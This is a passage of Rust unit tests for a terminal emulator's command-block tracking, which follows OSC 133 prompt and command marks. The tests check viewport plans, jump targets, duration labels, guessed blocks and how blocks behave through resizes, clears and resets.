            all.iter()
                .rev()
                .find(|block| block.prompt_line <= line)
                .filter(|block| {
                    block.state() != State::Prompt && block.end_line().is_none_or(|end| line < end)
                })
                .map(|block| block.id)
        };
        let first = all[0].prompt_line;
        let last = all.last().unwrap().prompt_line;
        for line in (first - 3..last + 3).step_by(7) {
            assert_eq!(
                h.blocks.block_at(line).map(|b| b.id),
                linear_at(line),
                "{line}"
            );
        }
        for block in all.iter().step_by(13) {
            assert_eq!(h.blocks.get(block.id), Some(block));
        }
        assert_eq!(h.blocks.get(0), None);
        assert_eq!(h.blocks.get(99_999), None);
        // The plan of a scrolled viewport is the plan of all blocks.
        for offset in [0usize, 5, 1234, 30_000] {
            h.term
                .scroll_display(alacritty_terminal::grid::Scroll::Bottom);
            h.term
                .scroll_display(alacritty_terminal::grid::Scroll::Delta(offset as i32));
            let top = h.blocks.viewport_top(&h.term);
            let reference = plan(all.iter(), top, h.term.screen_lines(), None, None);
            assert_eq!(h.plan(), reference, "offset {offset}");
        }
    }

    #[test]
    fn jump_targets_and_failed_commands() {
        let mut h = Harness::new(5, 20, 100);
        h.run("a", "o\r\n", 0, 1);
        h.run("b", "o\r\n", 1, 1);
        h.run("c", "o\r\n", 0, 1);
        h.run("d", "o\r\n", 2, 1);
        h.prompt();
        let lines: Vec<(i64, BlockId)> = h.blocks.iter().map(|b| (b.prompt_line, b.id)).collect();
        assert_eq!(lines, [(0, 1), (2, 2), (4, 3), (6, 4), (8, 5)]);
        assert!(h.blocks.has_failed());
        assert_eq!(h.blocks.jump_target(8, false, true), Some((6, 4)));
        assert_eq!(h.blocks.jump_target(6, false, true), Some((2, 2)));
        assert_eq!(h.blocks.jump_target(2, false, true), None);
        assert_eq!(h.blocks.jump_target(0, true, true), Some((2, 2)));
        assert_eq!(h.blocks.jump_target(2, true, true), Some((6, 4)));
        assert_eq!(h.blocks.jump_target(6, true, true), None);
        assert_eq!(h.blocks.jump_target(6, true, false), Some((8, 5)));
        // From the selected block while it is in view, else from the top of the view.
        assert_eq!(h.blocks.jump_origin(4, 5, Some(4), false), 6);
        assert_eq!(h.blocks.jump_origin(4, 5, Some(4), true), 6);
        assert_eq!(h.blocks.jump_origin(4, 5, Some(1), false), 4);
        assert_eq!(h.blocks.jump_origin(4, 5, Some(77), false), 4);
        assert_eq!(h.blocks.jump_origin(4, 5, None, false), 4);
        assert_eq!(h.blocks.jump_origin(4, 5, None, true), 9);
        // Without failures there is nothing to jump to.
        let mut h = Harness::new(5, 20, 100);
        h.run("a", "o\r\n", 0, 1);
        assert!(!h.blocks.has_failed());
        assert_eq!(h.blocks.jump_target(10, false, true), None);
    }

    #[test]
    fn header_info_follows_the_viewport() {
        let mut h = Harness::new(6, 30, 100);
        h.run("slow", "1\r\n2\r\n3\r\n", 0, 2500);
        h.run("bad", "x\r\n", 3, 100);
        h.feed("\x1b]133;A\x07$ \x1b]133;B\x07sleep 9\r\n\x1b]133;C\x07");
        let ids = ids(&h.blocks);
        // Prompts at absolute 0, 4 and 6; the cursor waits on line 7, the screen shows 2..=7.
        assert_eq!(h.blocks.viewport_top(&h.term), 2);
        let slow = h.blocks.header_info(&h.term, ids[0]).unwrap();
        assert_eq!(
            slow.row, 0,
            "the prompt is above: the header sticks to the first row"
        );
        assert_eq!(slow.state, State::Finished);
        assert_eq!(slow.duration, Some(Duration::from_millis(2500)));
        assert_eq!(
            (slow.exit, slow.failed(), slow.has_output),
            (Some(0), false, true)
        );
        let bad = h.blocks.header_info(&h.term, ids[1]).unwrap();
        assert_eq!((bad.row, bad.exit, bad.failed()), (2, Some(3), true));
        let running = h.blocks.header_info(&h.term, ids[2]).unwrap();
        assert_eq!(
            (running.row, running.state, running.duration),
            (4, State::Running, None)
        );
        // Scrolled up to the start: the newest is below the viewport.
        h.term
            .scroll_display(alacritty_terminal::grid::Scroll::Delta(2));
        assert_eq!(h.blocks.header_info(&h.term, ids[2]), None);
        assert_eq!(h.blocks.header_info(&h.term, ids[0]).unwrap().row, 0);
        // Unknown blocks, waiting prompts and the alternate screen have none.
        assert_eq!(h.blocks.header_info(&h.term, 99), None);
        h.feed("\x1b]133;D;0\x07");
        h.prompt();
        let waiting = h.blocks.iter().last().unwrap().id;
        assert_eq!(h.blocks.header_info(&h.term, waiting), None);
        h.feed("\x1b[?1049h");
        assert_eq!(h.blocks.header_info(&h.term, ids[1]), None);
    }

    #[test]
    fn redrawing_a_two_line_prompt_keeps_the_earlier_blocks() {
        let mut h = Harness::new(10, 40, 100);
        h.run("a", "o\r\n", 0, 10);
        h.run("b", "o\r\n", 0, 10);
        let before = ids(&h.blocks);
        // A prompt over two lines: the mark, a line of text, the prompt text, the end mark.
        h.feed("\x1b]133;A\x07~/src main\r\n$ \x1b]133;B\x07");
        let prompt_line = h.blocks.iter().last().unwrap().prompt_line;
        assert_eq!(h.blocks.len(), 3);
        // The prompt is repainted from its first line (window size change, reset-prompt).
        for _ in 0..3 {
            h.feed("\x1b[1A\r\x1b]133;A\x07~/src main\r\n$ \x1b]133;B\x07");
        }
        assert_eq!(h.blocks.len(), 3, "earlier blocks survive");
        assert_eq!(&ids(&h.blocks)[..2], &before[..]);
        let last = h.blocks.iter().last().unwrap();
        assert_eq!(
            (last.prompt_line, last.state()),
            (prompt_line, State::Prompt)
        );
        // And the next command still becomes a block of its own.
        h.feed("c\r\n\x1b]133;C\x07o\r\n\x1b]133;D;0\x07");
        assert_eq!(h.blocks.iter().last().unwrap().state(), State::Finished);
    }

    #[test]
    fn a_prompt_above_older_blocks_drops_only_the_blocks_it_covers() {
        let mut h = Harness::new(12, 20, 100);
        for n in 0..3 {
            h.run(&format!("c{n}"), "o\r\n", 0, 10);
        }
        h.prompt();
        assert_eq!(h.blocks.len(), 4);
        // The cursor is put back to the third line of the screen (nothing went to the history).
        h.feed("\x1b[3;1H\x1b]133;A\x07$ \x1b]133;B\x07");
        let lines: Vec<i64> = h.blocks.iter().map(|block| block.prompt_line).collect();
        assert_eq!(
            lines,
            vec![0, 2],
            "the first block stays, the new prompt takes the place of the others"
        );
    }

    #[test]
    fn a_panic_while_recording_switches_the_blocks_off_instead_of_killing_the_thread() {
        let mut h = Harness::new(10, 40, 100);
        h.run("ls", "out\r\n", 0, 5);
        assert!(!h.blocks.is_empty());
        let shared: Shared = Arc::new(Mutex::new(std::mem::take(&mut h.blocks)));
        INJECT_PANIC.with(|flag| flag.set(true));
        // The panic is caught (the test would fail on it) and reported as "not recorded".
        assert!(!record_guarded(
            &shared,
            &h.term,
            Mark::PromptStart,
            Instant::now()
        ));
        assert!(lock(&shared).is_empty(), "everything is dropped");
        assert!(lock(&shared).take_finished().is_empty());
        // Nothing is recorded afterwards, and nothing panics again.
        assert!(!record_guarded(
            &shared,
            &h.term,
            Mark::PromptStart,
            Instant::now()
        ));
        assert!(lock(&shared).is_empty());
        assert!(
            !shared.is_poisoned(),
            "the lock is not poisoned by a caught panic"
        );
    }

    #[test]
    fn clearing_the_history_drops_the_blocks() {
        let mut h = Harness::new(5, 20, 100);
        for n in 0..4 {
            h.run(&format!("c{n}"), "o\r\n", 0, 10);
        }
        h.prompt();
        assert!(h.term.history_size() > 0);
        // What `clear` sends: home, erase the screen, erase the scrollback.
        h.feed("\x1b[H\x1b[2J\x1b[3J");
        h.blocks.sync(&h.term);
        assert!(h.blocks.is_empty());
        // The prompt after it starts afresh.
        h.prompt();
        assert_eq!(h.blocks.len(), 1);
        assert_eq!(h.blocks.iter().next().unwrap().prompt_line, 0);
    }

    #[test]
    fn clearing_only_the_screen_keeps_following() {
        let mut h = Harness::new(5, 20, 100);
        for n in 0..3 {
            h.run(&format!("c{n}"), "o\r\n", 0, 10);
        }
        h.prompt();
        // Ctrl+L style: the screen's content moves into the history, nothing is lost.
        h.feed("\x1b[H\x1b[2J");
        h.blocks.sync(&h.term);
        assert_eq!(h.blocks.len(), 4);
        for block in h.blocks.iter() {
            let line = h.blocks.grid_line(block.prompt_line) as i32;
            assert_eq!(
                h.term.grid()[Line(line)][Column(0)].c,
                '$',
                "block {}",
                block.id
            );
        }
    }

    #[test]
    fn a_reset_drops_the_blocks() {
        let mut h = Harness::new(5, 20, 100);
        for n in 0..4 {
            h.run(&format!("c{n}"), "o\r\n", 0, 10);
        }
        h.feed("\x1bc");
        h.blocks.sync(&h.term);
        assert!(h.blocks.is_empty());
    }

    #[test]
    fn a_resize_that_reflows_drops_the_blocks() {
        let mut h = Harness::new(5, 20, 100);
        for n in 0..4 {
            h.run(&format!("c{n}"), "a rather long line of output\r\n", 0, 10);
        }
        h.prompt();
        h.term.resize(crate::search::tests::Size::new(5, 12));
        h.blocks.sync(&h.term);
        assert!(h.blocks.is_empty());
    }

    #[test]
    fn making_the_window_taller_or_shorter_keeps_the_blocks_in_place() {
        let mut h = Harness::new(5, 20, 100);
        for n in 0..4 {
            h.run(&format!("c{n}"), "o\r\n", 0, 10);
        }
        h.prompt();
        for lines in [8, 3, 6, 5] {
            h.term.resize(crate::search::tests::Size::new(lines, 20));
            h.blocks.sync(&h.term);
            assert!(!h.blocks.is_empty(), "lines {lines}");
            for block in h.blocks.iter() {
                let line = h.blocks.grid_line(block.prompt_line) as i32;
                assert_eq!(
                    h.term.grid()[Line(line)][Column(0)].c,
                    '$',
                    "lines {lines} block {}",
                    block.id
                );
            }
        }
    }

    #[test]
    fn nothing_is_recorded_on_the_alternate_screen_and_nothing_moves() {
        let mut h = Harness::new(5, 20, 100);
        h.run("vim", "", 0, 10);
        h.prompt();
        h.feed("vim\r\n\x1b]133;C\x07");
        let line_before = h.blocks.iter().next().unwrap().prompt_line;
        h.feed("\x1b[?1049h");
        h.feed("\x1b]133;A\x07\x1b]133;B\x07\x1b]133;C\x07\x1b]133;D;3\x07");
        for n in 0..20 {
            h.feed(&format!("\r\nin the editor {n}"));
        }
        h.blocks.sync(&h.term);
        assert_eq!(h.blocks.len(), 2, "no marks on the alternate screen");
        assert_eq!(h.blocks.iter().next().unwrap().prompt_line, line_before);
        assert!(
            h.plan().is_empty(),
            "nothing is drawn on the alternate screen"
        );
        h.feed("\x1b[?1049l");
        h.feed("\x1b]133;D;0\x07");
        let last = h.blocks.iter().last().unwrap();
        assert_eq!(
            (last.state(), last.exit),
            (State::Finished, Some(0)),
            "the command ended on the main screen"
        );
        assert_eq!(h.blocks.len(), 2);
        let line = h
            .blocks
            .grid_line(h.blocks.iter().next().unwrap().prompt_line) as i32;
        assert_eq!(h.term.grid()[Line(line)][Column(0)].c, '$');
    }

    #[test]
    fn without_scrollback_nothing_is_kept() {
        let mut h = Harness::new(5, 20, 0);
        h.blocks.set_scrollback(0);
        h.run("ls", "a\r\n", 0, 10);
        assert!(h.blocks.is_empty());
        h.blocks.set_scrollback(100);
        h.prompt();
        assert_eq!(h.blocks.len(), 1);
        h.blocks.set_scrollback(0);
        assert!(h.blocks.is_empty());
    }

    #[test]
    fn prompt_targets_for_jumping() {
        let mut h = Harness::new(5, 20, 100);
        for n in 0..3 {
            h.run(&format!("c{n}"), "o\r\n", 0, 10);
        }
        h.prompt();
        let prompts: Vec<i64> = h.blocks.iter().map(|block| block.prompt_line).collect();
        assert_eq!(prompts, [0, 2, 4, 6]);
        assert_eq!(h.blocks.prompt_target(6, false), Some(4));
        assert_eq!(h.blocks.prompt_target(4, false), Some(2));
        assert_eq!(h.blocks.prompt_target(0, false), None);
        assert_eq!(h.blocks.prompt_target(0, true), Some(2));
        assert_eq!(h.blocks.prompt_target(3, true), Some(4));
        assert_eq!(h.blocks.prompt_target(6, true), None);
        assert_eq!(h.blocks.prompt_target(-5, false), None);
        assert_eq!(h.blocks.prompt_target(-5, true), Some(0));
    }

    #[test]
    fn finished_block_lookup_by_line() {
        let mut h = Harness::new(10, 20, 100);
        h.run("a", "1\r\n2\r\n", 0, 10);
        h.run("b", "3\r\n", 1, 10);
        h.feed("\x1b]133;A\x07$ \x1b]133;B\x07sleep\r\n\x1b]133;C\x07");
        let ids = ids(&h.blocks);
        assert_eq!(h.blocks.finished_block_at(0).map(|b| b.id), Some(ids[0]));
        assert_eq!(h.blocks.finished_block_at(2).map(|b| b.id), Some(ids[0]));
        assert_eq!(h.blocks.finished_block_at(3).map(|b| b.id), Some(ids[1]));
        assert_eq!(h.blocks.finished_block_at(4).map(|b| b.id), Some(ids[1]));
        assert_eq!(
            h.blocks.finished_block_at(5),
            None,
            "the running block is not finished"
        );
        assert_eq!(h.blocks.finished_block_at(-3), None);
    }

    #[test]
    fn select_output_selects_exactly_the_output_lines() {
        let mut h = Harness::new(10, 20, 100);
        h.run("ls", "a\r\nb\r\n", 0, 10);
        h.prompt();
        let id = h.blocks.iter().next().unwrap().id;
        assert!(h.blocks.select_output(&mut h.term, id));
        assert_eq!(h.term.selection_to_string().as_deref(), Some("a\nb"));
        // Unknown id and unfinished blocks select nothing.
        assert!(!h.blocks.select_output(&mut h.term, 999));
        let current = h.blocks.iter().last().unwrap().id;
        assert!(!h.blocks.select_output(&mut h.term, current));
    }

    #[test]
    fn the_selection_of_scrolled_output_uses_the_grid_lines_from_now() {
        let mut h = Harness::new(5, 20, 100);
        h.run("ls", "a\r\nb\r\n", 0, 10);
        h.prompt();
        for n in 0..20 {
            h.feed(&format!("\r\nfiller {n}"));
        }
        let id = h.blocks.iter().next().unwrap().id;
        assert!(h.blocks.select_output(&mut h.term, id));
        assert_eq!(h.term.selection_to_string().as_deref(), Some("a\nb"));
    }

    #[test]
    fn plan_has_separators_markers_and_durations() {
        let mut h = Harness::new(12, 30, 100);
        h.run("slow", "x\r\n", 0, 3400);
        h.run("fast", "y\r\n", 0, 100);
        h.run("bad", "z\r\n", 2, 5000);
        h.prompt();
        let plan = h.plan();
        // Blocks start at rows 0, 2, 4 and the current prompt at 6; row 0 has nothing above it.
        let rows: Vec<usize> = plan.separators.iter().map(|s| s.row).collect();
        assert_eq!(rows, [2, 4, 6]);
        assert!(plan.separators.iter().all(|s| !s.estimated && !s.selected));
        assert_eq!(
            plan.markers
                .iter()
                .map(|m| (m.first_row, m.last_row, m.failed, m.selected))
                .collect::<Vec<_>>(),
            [
                (0, 1, false, false),
                (2, 3, false, false),
                (4, 5, true, false)
            ]
        );
        // The selected block is marked in the plan, its separator too.
        let selected = h.blocks.plan_for(&h.term, None, Some(2));
        let marked: Vec<_> = selected
            .markers
            .iter()
            .filter(|m| m.selected)
            .map(|m| m.block)
            .collect();
        assert_eq!(marked, [2]);
        let separators: Vec<_> = selected
            .separators
            .iter()
            .map(|s| (s.row, s.selected))
            .collect();
        assert_eq!(separators, [(2, true), (4, false), (6, false)]);
        assert_eq!(
            plan.labels,
            [(0, "3.4 s".to_owned()), (4, "5.0 s".to_owned())]
        );
        assert_eq!(plan.marker_at(3).map(|m| m.block), Some(2));
        assert_eq!(plan.marker_at(6), None);
        assert_eq!(plan.marker_at(11), None);
        // The lookup without a plan finds the same.
        for row in 0..12 {
            assert_eq!(
                h.blocks.marker_at(&h.term, row),
                plan.marker_at(row).map(|m| m.block),
                "row {row}"
            );
        }
    }

    #[test]
    fn plan_for_a_scrolled_viewport_clips_to_the_rows() {
        let mut h = Harness::new(6, 30, 100);
        for n in 0..4 {
            h.run(&format!("c{n}"), "o\r\no\r\n", 0, 3000);
        }
        h.prompt();
        h.term
            .scroll_display(alacritty_terminal::grid::Scroll::Delta(5));
        let plan = h.plan();
        let top = h.blocks.viewport_top(&h.term);
        for marker in &plan.markers {
            assert!(
                marker.first_row <= marker.last_row && marker.last_row < 6,
                "{marker:?}"
            );
        }
        // Every separator row is the row of a prompt that really is on the screen.
        for separator in &plan.separators {
            let abs = top + separator.row as i64;
            let line = h.blocks.grid_line(abs) as i32;
            assert_eq!(h.term.grid()[Line(line)][Column(0)].c, '$');
        }
        assert!(plan
            .labels
            .iter()
            .all(|(row, text)| *row < 6 && text == "3.0 s"));
        for row in 0..6 {
            assert_eq!(
                h.blocks.marker_at(&h.term, row),
                plan.marker_at(row).map(|m| m.block),
                "row {row}"
            );
        }
    }

    #[test]
    fn plan_of_a_pane_without_blocks_is_empty() {
        let mut h = Harness::new(5, 20, 100);
        h.feed("plain output\r\nmore\r\n");
        assert!(h.plan().is_empty());
        assert_eq!(plan(std::iter::empty(), 0, 5, None, None), Plan::default());
    }

    #[test]
    fn a_running_block_has_no_marker_and_no_duration_yet() {
        let mut h = Harness::new(8, 20, 100);
        h.feed("\x1b]133;A\x07$ \x1b]133;B\x07sleep 5\r\n\x1b]133;C\x07");
        h.tick(10_000);
        let plan = h.plan();
        assert!(plan.markers.is_empty());
        assert!(plan.labels.is_empty());
        assert_eq!(h.blocks.iter().next().unwrap().duration(), None);
    }

    #[test]
    fn start_times_go_in_front_of_durations_only_when_wanted() {
        let mut h = Harness::new(12, 40, 100);
        h.run("slow", "x\r\n", 0, 3400);
        h.run("fast", "y\r\n", 0, 100);
        h.feed("\x1b]133;A\x07$ \x1b]133;B\x07sleep 5\r\n\x1b]133;C\x07");
        // 2026-12-24 03:15:07 UTC, 03:15:09 and 03:15:20 for the three commands.
        let at = |secs: u64| SystemTime::UNIX_EPOCH + Duration::from_secs(secs);
        for (block, secs) in h.blocks.list.iter_mut().zip([0, 2, 13]) {
            block.started_wall = Some(at(1_798_082_107 + secs));
        }
        let top = h.blocks.viewport_top(&h.term);
        let rows = h.term.screen_lines();
        let utc = plan(h.blocks.iter(), top, rows, Some(ClockZone::Utc), None);
        assert_eq!(
            utc.labels,
            [
                (0, "03:15:07 · 3.4 s".to_owned()),
                // A short command: only its start.
                (2, "03:15:09".to_owned()),
                // Still running: only its start.
                (4, "03:15:20".to_owned()),
            ]
        );
        // Off: the durations as before.
        let off = plan(h.blocks.iter(), top, rows, None, None);
        assert_eq!(off.labels, [(0, "3.4 s".to_owned())]);
        // A block whose start was never seen on the wall clock shows its duration only.
        h.blocks.list[0].started_wall = None;
        let utc = plan(h.blocks.iter(), top, rows, Some(ClockZone::Utc), None);
        assert_eq!(utc.labels[0], (0, "3.4 s".to_owned()));
        // A prompt that has not run anything has no label.
        h.feed("\x1b]133;D;0\x07\r\n");
        h.prompt();
        let utc = plan(h.blocks.iter(), top, rows, Some(ClockZone::Utc), None);
        assert!(utc.labels.iter().all(|(row, _)| *row != 6), "{utc:?}");
    }

    #[test]
    fn a_started_command_knows_its_wall_clock_time() {
        let mut h = Harness::new(8, 20, 100);
        let before = SystemTime::now() - Duration::from_secs(1);
        h.feed("\x1b]133;A\x07$ \x1b]133;B\x07true\r\n\x1b]133;C\x07");
        let started = h.blocks.iter().next().unwrap().started_wall.expect("set");
        assert!(started >= before && started <= SystemTime::now() + Duration::from_secs(1));
    }

    #[test]
    fn durations_are_formatted_for_reading() {
        let f = |ms: u64| format_duration(Duration::from_millis(ms));
        assert_eq!(f(0), "0.0 s");
        assert_eq!(f(450), "0.4 s");
        assert_eq!(f(2000), "2.0 s");
        assert_eq!(f(3450), "3.4 s");
        assert_eq!(f(59_949), "59.9 s");
        assert_eq!(f(59_999), "59.9 s");
        assert_eq!(f(60_000), "1 m 00 s");
        assert_eq!(f(125_000), "2 m 05 s");
        assert_eq!(f(3_599_000), "59 m 59 s");
        assert_eq!(f(3_600_000), "1 h 00 m");
        assert_eq!(f(3_725_000), "1 h 02 m");
        // German uses a decimal comma.
        crate::i18n::set_language(crate::i18n::Lang::De);
        let german = f(3450);
        crate::i18n::set_language(crate::i18n::Lang::En);
        assert_eq!(german, "3,4 s");
    }

    #[test]
    fn prompts_and_enter_without_marks_make_estimated_blocks() {
        let mut h = Harness::new(10, 40, 100);
        h.guess("make", "building\r\ndone\r\n", 3000);
        // The next prompt ends the command.
        h.feed("me@box:~$ ");
        h.estimate(Estimate::Prompt);
        let blocks: Vec<_> = h.blocks.iter().cloned().collect();
        assert_eq!(blocks.len(), 2);
        let first = &blocks[0];
        assert!(first.estimated);
        assert_eq!(first.state(), State::Finished);
        assert_eq!((first.prompt_line, first.prompt_col), (0, 0));
        assert_eq!(first.cmd_start, Some(Pos { line: 0, col: 10 }));
        assert_eq!((first.output_start, first.output_end), (Some(1), Some(3)));
        assert_eq!(first.exit, None, "the exit code is never known");
        assert!(!first.failed());
        assert_eq!(first.duration(), Some(Duration::from_millis(3000)));
        assert_eq!(
            h.blocks.command_text(&h.term, first.id).as_deref(),
            Some("make")
        );
        let (output, _) = h
            .blocks
            .output_text(&h.term, first.id, MAX_TEXT_BYTES)
            .unwrap();
        assert_eq!(output, "building\ndone");
        assert_eq!(
            (
                blocks[1].estimated,
                blocks[1].state(),
                blocks[1].prompt_line
            ),
            (true, State::Prompt, 3)
        );
        // Reported like a marked one, flagged as a guess.
        let finished = h.blocks.take_finished();
        assert_eq!(finished.len(), 1);
        assert!(finished[0].block.estimated);
        assert_eq!(finished[0].command, "make");
        // A guessed prompt is no marked one: the `user@host` detection keeps watching it, and
        // copying without prompts only leaves out what marks say exactly.
        assert_eq!(h.blocks.open_prompt(&h.term), None);
        assert!(h.blocks.prompt_regions(&h.term).is_empty());
        // An empty Enter starts nothing: the next prompt replaces the waiting one.
        h.feed("\r\nme@box:~$ ");
        h.estimate(Estimate::Prompt);
        assert_eq!(h.blocks.len(), 2);
        assert_eq!(h.blocks.iter().last().unwrap().prompt_line, 4);
    }

    #[test]
    fn marks_win_over_estimated_blocks() {
        // Marks after a guessed prompt that are not a prompt themselves are ignored.
        let mut h = Harness::new(10, 40, 100);
        h.feed("me@box:~$ ");
        h.estimate(Estimate::Prompt);
        h.feed("\x1b]133;B\x07\x1b]133;C\x07\x1b]133;D;1\x07");
        let block = h.blocks.iter().next().unwrap();
        assert_eq!((block.estimated, block.state()), (true, State::Prompt));
        // A real prompt replaces a guessed one that waits.
        h.feed("\r\n");
        h.prompt();
        assert_eq!(h.blocks.len(), 1);
        assert!(!h.blocks.iter().next().unwrap().estimated);

        // A real prompt ends a guessed command (exit unknown).
        let mut h = Harness::new(10, 40, 100);
        h.guess("bash", "", 10);
        h.prompt();
        let blocks: Vec<_> = h.blocks.iter().cloned().collect();
        assert_eq!(blocks.len(), 2);
        assert!(blocks[0].estimated && blocks[0].state() == State::Finished);
        assert_eq!(blocks[0].exit, None);
        assert!(!blocks[1].estimated);

        // While a marked prompt waits or a marked command runs nothing is guessed: an `ssh`
        // typed into an integrated shell stays one block.
        let mut h = Harness::new(10, 40, 100);
        h.prompt();
        h.feed("ssh web\r\n\x1b]133;C\x07");
        h.feed("me@web:~$ ");
        h.estimate(Estimate::Prompt);
        h.estimate(Estimate::Command);
        h.feed("ls\r\nfile\r\nme@web:~$ ");
        h.estimate(Estimate::Prompt);
        assert_eq!(h.blocks.len(), 1);
        assert_eq!(h.blocks.iter().next().unwrap().state(), State::Running);
        h.feed("\r\n\x1b]133;D;0\x07");
        h.prompt();
        h.estimate(Estimate::Prompt);
        let states: Vec<_> = h.blocks.iter().map(|b| (b.estimated, b.state())).collect();
        assert_eq!(
            states,
            [(false, State::Finished), (false, State::Prompt)],
            "the marked prompt that waits is not replaced by a guess"
        );
    }

    #[test]
    fn estimated_blocks_follow_the_scrolling() {
        let mut h = Harness::new(5, 20, 100);
        for n in 0..6 {
            h.guess(&format!("c{n}"), "o\r\n", 10);
        }
        h.feed("me@box:~$ ");
        h.estimate(Estimate::Prompt);
        for n in 0..10 {
            h.feed(&format!("\r\nfiller {n}"));
        }
        h.blocks.sync(&h.term);
        assert_eq!(h.blocks.len(), 7);
        for block in h.blocks.iter() {
            assert!(block.estimated);
            let line = h.blocks.grid_line(block.prompt_line) as i32;
            assert_eq!(h.term.grid()[Line(line)][Column(0)].c, 'm', "{}", block.id);
        }
    }

    #[test]
    fn failed_means_a_non_zero_exit_code() {
        let mut h = Harness::new(8, 20, 100);
        h.run("a", "", 0, 1);
        h.run("b", "", 1, 1);
        h.run("c", "", 130, 1);
        h.feed("\x1b]133;A\x07$ \x1b]133;B\x07d\r\n\x1b]133;C\x07\x1b]133;D\x07");
        let failed: Vec<_> = h.blocks.iter().map(|b| (b.exit, b.failed())).collect();
        assert_eq!(
            failed,
            [
                (Some(0), false),
                (Some(1), true),
                (Some(130), true),
                (None, false)
            ]
        );
    }

    /// The start of a command whose output comes next (`A`, `B`, the command, `C`).
    fn start(h: &mut Harness, command: &str) {
        h.feed(&format!(
            "\x1b]133;A\x07$ \x1b]133;B\x07{command}\r\n\x1b]133;C\x07"
        ));
    }

    #[test]
    fn a_running_command_survives_output_that_pushes_its_start_out_of_the_history() {
        let mut h = Harness::new(5, 20, 10);
        h.run("one", "x\r\n", 0, 10);
        start(&mut h, "make");
        // The GUI looks after every bit of output; far more than the history keeps.
        for n in 0..40 {
            h.feed(&format!("line {n}\r\n"));
            h.blocks.sync(&h.term);
        }
        let running: Vec<_> = h.blocks.iter().map(Block::state).collect();
        assert_eq!(
            running,
            [State::Running],
            "the finished one went, not the running one"
        );
        h.blocks.check().unwrap();
        let id = h.blocks.iter().next().unwrap().id;
        // Its command is still known (read when it started) and nothing in view is lost.
        assert_eq!(h.blocks.command_text(&h.term, id).as_deref(), Some("make"));
        assert!(h.blocks.plan_for(&h.term, None, None).markers.is_empty());
        h.tick(5000);
        h.feed("\x1b]133;D;2\x07");
        let finished = h.blocks.take_finished();
        let last = finished.last().expect("reported");
        assert_eq!(
            (last.command.as_str(), last.exit, last.duration),
            ("make", Some(2), Some(Duration::from_millis(5000)))
        );
        h.prompt();
        h.blocks.check().unwrap();
    }

    #[test]
    fn the_end_of_a_command_is_reported_after_its_blocks_were_dropped() {
        // A resize that reflows, cleared history, a reset: each drops the blocks while the
        // command runs. Its end still comes with its exit code and duration.
        type Dropping = fn(&mut Harness);
        let drops: [(&str, Dropping); 3] = [
            ("reflow", |h| {
                h.term.resize(crate::search::tests::Size::new(5, 12));
            }),
            ("clear history", |h| h.feed("\x1b[3J")),
            ("reset", |h| h.feed("\x1bc")),
        ];
        for (what, drop) in drops {
            let mut h = Harness::new(5, 20, 100);
            for n in 0..4 {
                h.run(&format!("c{n}"), "a rather long line of output\r\n", 0, 10);
            }
            let _ = h.blocks.take_finished();
            start(&mut h, "sleep 9");
            h.feed("still a rather long line\r\n");
            h.blocks.sync(&h.term);
            drop(&mut h);
            h.blocks.sync(&h.term);
            assert!(h.blocks.is_empty(), "{what}: the blocks went");
            h.tick(9000);
            h.feed("\x1b]133;D;1\x07");
            let finished = h.blocks.take_finished();
            assert_eq!(finished.len(), 1, "{what}");
            assert_eq!(
                (finished[0].command.as_str(), finished[0].exit),
                ("sleep 9", Some(1)),
                "{what}"
            );
            assert_eq!(finished[0].duration, Some(Duration::from_millis(9000)));
            // Reported once; the next prompt starts afresh.
            h.prompt();
            assert!(h.blocks.take_finished().is_empty(), "{what}");
            assert_eq!(h.blocks.len(), 1);
            h.blocks.check().unwrap();
        }
    }

    #[test]
    fn a_dropped_command_without_an_end_mark_ends_at_the_next_prompt() {
        let mut h = Harness::new(5, 20, 100);
        h.run("c", "a rather long line of output\r\n", 0, 10);
        let _ = h.blocks.take_finished();
        start(&mut h, "vi");
        h.term.resize(crate::search::tests::Size::new(5, 12));
        h.blocks.sync(&h.term);
        assert!(h.blocks.is_empty());
        h.tick(700);
        h.prompt();
        let finished = h.blocks.take_finished();
        assert_eq!(finished.len(), 1);
        assert_eq!(
            (finished[0].command.as_str(), finished[0].exit),
            ("vi", None)
        );
        assert_eq!(finished[0].duration, Some(Duration::from_millis(700)));
    }

    #[test]
    fn clear_while_a_command_runs_still_reports_its_end() {
        // `clear` puts the cursor home: its end mark comes above where its output started.
        let mut h = Harness::new(5, 20, 100);
        h.prompt();
        h.feed("\r\n\r\n\r\n");
        start(&mut h, "clear");
        h.feed("\x1b[H\x1b[2J\x1b[3J\x1b]133;D;0\x07");
        let finished = h.blocks.take_finished();
        assert_eq!(finished.len(), 1);
        assert_eq!(
            (finished[0].command.as_str(), finished[0].exit),
            ("clear", Some(0))
        );
    }

    #[test]
    fn a_dropped_guessed_command_ends_at_the_next_guessed_prompt() {
        let mut h = Harness::new(5, 20, 100);
        h.feed("me@box:~$ ");
        h.estimate(Estimate::Prompt);
        h.blocks.note_submitted(Some("make all"));
        h.feed("make all");
        assert!(h
            .blocks
            .record_estimated(&h.term, Estimate::Command, h.clock));
        h.feed("\r\na rather long line of output\r\n");
        h.term.resize(crate::search::tests::Size::new(5, 12));
        h.blocks.sync(&h.term);
        assert!(h.blocks.is_empty());
        h.tick(3000);
        h.feed("me@box:~$ ");
        h.estimate(Estimate::Prompt);
        let finished = h.blocks.take_finished();
        assert_eq!(finished.len(), 1);
        let done = &finished[0];
        assert!(done.block.estimated);
        assert_eq!(
            (done.command.as_str(), done.exit, done.duration),
            ("make all", None, Some(Duration::from_millis(3000)))
        );
    }

    #[test]
    fn record_estimated_says_whether_it_recorded() {
        let mut h = Harness::new(10, 40, 100);
        // Enter without a guessed prompt: nothing.
        assert!(!h
            .blocks
            .record_estimated(&h.term, Estimate::Command, h.clock));
        // While a marked command runs nothing is guessed (an `ssh` inside it).
        start(&mut h, "ssh web");
        h.feed("admin@web:~$ ");
        assert!(!h
            .blocks
            .record_estimated(&h.term, Estimate::Prompt, h.clock));
        assert!(!h
            .blocks
            .record_estimated(&h.term, Estimate::Command, h.clock));
        h.feed("\x1b]133;D;0\x07\r\n");
        h.feed("me@box:~$ ");
        assert!(h
            .blocks
            .record_estimated(&h.term, Estimate::Prompt, h.clock));
        h.feed("ls");
        assert!(h
            .blocks
            .record_estimated(&h.term, Estimate::Command, h.clock));
        // Twice: the command already runs.
        assert!(!h
            .blocks
            .record_estimated(&h.term, Estimate::Command, h.clock));
    }

    /// A zsh-like prompt on a row 40 wide with a right prompt `~/projects` ending one column
    /// before the edge, then `command` typed after the prompt.
    fn with_right_prompt(h: &mut Harness, command: &str) {
